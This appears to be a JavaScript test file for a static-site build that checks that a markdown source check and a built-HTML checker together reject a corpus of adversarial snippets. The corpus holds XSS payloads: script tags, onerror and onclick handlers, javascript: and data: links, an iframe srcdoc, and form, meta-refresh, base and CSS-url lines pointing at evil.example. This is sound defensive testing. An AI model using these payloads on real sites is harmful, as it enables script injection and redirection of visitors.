// A differential test between the source check (which renders the page with
// satteri, the renderer Astro 7's @astrojs/markdown-satteri runs, resolved by
// scripts/satteri.mjs exactly as the build resolves it) and the dist rules
// (scripts/check-dist-html.mjs) that read what is built. For a corpus of
// adversarial snippets, EITHER the source check refuses it, OR the rendered
// output holds to the dist rules. Both outcomes are asserted explicitly: a
// snippet that is neither refused nor clean fails.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { markdownToHtml } from '../scripts/satteri.mjs';
import { rawHtmlProblems } from '../scripts/raw-html.mjs';
import { htmlProblems } from '../scripts/check-dist-html.mjs';
import { C1_VECTORS, BENIGN } from './helpers/vectors.mjs';

const render = async (md) => (await markdownToHtml(md, { features: { gfm: true, smartPunctuation: true, directive: true, frontmatter: true } })).html;
const wrapPage = (body) => `<!doctype html><html><head><title>t</title></head><body>${body}</body></html>`;

const CORPUS = {
	...C1_VECTORS,
	'indented code left after a dropped H1': '    <script>alert(1)</script>\n\ntext\n',
	'a script in a table cell': '| a | b |\n|---|---|\n| <script>alert(1)</script> | `x` |\n',
	'a pipe and an img in a table cell': '| a | b |\n|---|---|\n| `a|b` <img src=x onerror=alert(1)> | y |\n',
	'a javascript: autolink': '<javascript:alert(1)>\n',
	'a javascript: inline link': '[x](javascript:alert(1))\n',
	'an entity-encoded javascript: link': '[x](&#106;avascript:alert(1))\n',
	'a javascript: reference definition': '[x][r]\n\n[r]: javascript:alert(1)\n',
	'a data: image': '![x](data:text/html,<script>alert(1)</script>)\n',
	'html block type 1 (script)': '<script>\nalert(1)\n</script>\n',
	'html block type 1 (pre then script)': '<pre>\n</pre><script>alert(1)</script>\n',
	'html block type 2 (comment)': '<!-- x -->\n<img src=x onerror=alert(1)>\n',
	'html block type 3 (processing instruction)': '<?php echo 1 ?>\n<img src=x onerror=alert(1)>\n',
	'html block type 4 (declaration)': '<!DOCTYPE html>\n<img src=x onerror=alert(1)>\n',
	'html block type 5 (CDATA)': '<![CDATA[\n<img src=x onerror=alert(1)>\n]]>\n',
	'html block type 6 (div)': '<div>\n<img src=x onerror=alert(1)>\n</div>\n',
	'html block type 7 (a lone tag)': '<x-foo onclick="alert(1)">\n',
	'inline html with an event handler': 'a <b onmouseover="alert(1)">b</b> c\n',
	'a style attribute fetching another origin': '<span style="background:url(https://evil.example/a)">x</span>\n',
	'a numeric entity in a tag name': '<&#115;cript>alert(1)</&#115;cript>\n',
	'a form posting elsewhere': '<form action="https://evil.example/" method="post"><input name=a></form>\n',
	'a meta refresh': '<meta http-equiv="refresh" content="0;url=https://evil.example/">\n',
	'a base': '<base href="https://evil.example/">\n',
	'an iframe srcdoc': '<iframe srcdoc="<script>alert(1)</script>"></iframe>\n',
	'a link title that closes an attribute': '[x](/a "t\\" onclick=\\"alert(1)")\n',
	'a code fence holding a script (inert)': '```html\n<script>alert(1)</script>\n```\n',
	'a code span holding a script (inert)': 'use `<script>alert(1)</script>` here\n',
	'plain prose, a table and a list': '# T\n\ntext **b** _i_ [a](/docs/)\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n- x\n- y\n',
};

for (const [name, md] of Object.entries(CORPUS)) {
	test(`differential: ${name}`, async () => {
		const source = rawHtmlProblems('x.md', `# T\n\n${md}`, { frontMatter: false });
		const html = await render(md);
		const problems = htmlProblems(wrapPage(html), 'out.html', new Set());
		const refused = source.length > 0;
		const clean = problems.length === 0;
		assert.ok(refused || clean, `${name}: the source passed and the rendered output is not acceptable: ${JSON.stringify(html.slice(0, 200))} ${JSON.stringify(problems)}`);
	});
}

test('differential: the benign corpus renders clean by the dist rules too, and is not refused at the source', async () => {
	for (const [name, md] of Object.entries(BENIGN)) {
		assert.deepEqual(rawHtmlProblems('x.md', `# T\n\n${md}`, { frontMatter: false }), [], name);
		assert.deepEqual(htmlProblems(wrapPage(await render(md)), 'out.html', new Set()), [], name);
	}
});

test('differential: the corpus is not vacuous: most of it is refused at the source, and the rest renders clean', async () => {
	let refused = 0;
	for (const md of Object.values(CORPUS)) if (rawHtmlProblems('x.md', `# T\n\n${md}`, { frontMatter: false }).length > 0) refused++;
	assert.ok(refused >= 20, `only ${refused} snippets are refused at the source`);
});
